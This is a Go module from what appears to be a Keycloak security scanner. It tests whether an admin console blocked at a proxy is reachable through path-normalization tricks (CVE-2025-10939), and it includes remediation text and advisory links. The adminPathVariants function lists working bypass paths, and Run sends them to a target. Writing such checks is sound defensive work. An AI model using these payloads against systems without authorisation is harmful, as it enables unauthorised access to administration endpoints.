package vuln

import (
	"context"
	"fmt"
	"net/url"
	"strings"

	"github.com/hakanyavuz/keyclohack/internal/httpclient"
	"github.com/hakanyavuz/keyclohack/internal/model"
	"github.com/hakanyavuz/keyclohack/internal/module"
)

func adminPathBypassInfo() module.Info {
	return module.Info{
		ID:       "core-admin-path-bypass",
		Name:     "Admin console reachable through a path-normalization bypass",
		Severity: model.High,
		Category: "misconfig",
		Tags:     []string{"keycloak", "admin", "access-control", "path-bypass", "cve-2025-10939"},
		Description: "Compares the admin console response with path-trick variants (matrix parameters and dot " +
			"segments such as //admin;/master/console/). A finding is reported only when a blocked baseline " +
			"(HTTP 403 or 404) becomes reachable (HTTP 200 or redirect) through a variant, which indicates that a " +
			"proxy path rule or reverse-proxy ACL can be bypassed. A reachable baseline makes the test inconclusive.",
		Impact: "If the admin console path is blocked only at the reverse proxy or WAF, a crafted path can reach " +
			"the Keycloak admin endpoints anyway and expose the authentication and administration surface.",
		Remediation: "Do not rely on path-based blocking for the admin console. Restrict /admin with proper " +
			"network controls and authentication, normalize request paths at the proxy (reject ; matrix parameters " +
			"and dot segments), and upgrade keycloak-quarkus-server to 26.4.4 or later for CVE-2025-10939.",
		References: []string{
			"https://github.com/advisories/GHSA-vjr8-56p3-fmqq",
			"https://nvd.nist.gov/vuln/detail/CVE-2025-10939",
		},
		Authors: []string{"keyclohack"},
		Source:  "native",
	}
}

type adminPathBypass struct{ module.Base }

func newAdminPathBypass() *adminPathBypass {
	return &adminPathBypass{Base: module.NewBase(adminPathBypassInfo())}
}

// adminPathVariants returns path-normalization bypass candidates for a realm.
func adminPathVariants(realm string) []string {
	r := url.PathEscape(realm)
	return []string{
		"//admin;/" + r + "/console/",
		"/admin;/" + r + "/console/",
		"/admin/..;/" + r + "/console/",
		"//admin%3B/" + r + "/console/",
		"/admin%3B/" + r + "/console/",
		"/admin/..%3B/" + r + "/console/",
		"/admin/..%3b/" + r + "/console/",
		"/realms/" + r + "/..;/admin/" + r + "/console/",
		"/realms/" + r + "/..%3B/admin/" + r + "/console/",
		"/%2e/admin/" + r + "/console/",
	}
}

func (m *adminPathBypass) Run(ctx context.Context, tc *module.Context) ([]*model.Finding, error) {
	if tc == nil || tc.Target == nil || tc.HTTP == nil {
		return nil, nil
	}
	realm := tc.Realm()
	baseURL := strings.TrimRight(tc.Target.BaseURL, "/")
	if baseURL == "" {
		return nil, nil
	}
	baselineURL := baseURL + "/admin/" + url.PathEscape(realm) + "/console/"
	baseline, err := tc.HTTP.Get(ctx, baselineURL,
		httpclient.WithNoCache(),
		httpclient.WithFollowRedirects(false),
		httpclient.WithHeader("Accept", "text/html,application/xhtml+xml"))
	if err != nil {
		return nil, nil
	}
	// Only a blocked baseline is a meaningful starting point. When the console
	// is already reachable the path trick adds no information.
	if baseline.Status != 403 && baseline.Status != 404 {
		return nil, nil
	}
	client := tc.Fork()
	if client == nil {
		client = tc.HTTP
	}
	for _, variant := range adminPathVariants(realm) {
		target := baseURL + variant
		resp, err := client.Get(ctx, target,
			httpclient.WithNoCache(),
			httpclient.WithFollowRedirects(false),
			httpclient.WithHeader("Accept", "text/html,application/xhtml+xml"))
		if err != nil {
			continue
		}
		if resp.Status != 200 && !isRedirectStatus(resp.Status) {
			continue
		}
		f := tc.NewFinding(m.Info())
		f.Realm = realm
		f.Confidence = model.Firm
		attachEvidence(f, resp)
		f.Evidence = fmt.Sprintf("baseline %s returned HTTP %d but variant %s returned HTTP %d",
			baselineURL, baseline.Status, target, resp.Status)
		return []*model.Finding{f}, nil
	}
	return nil, nil
}
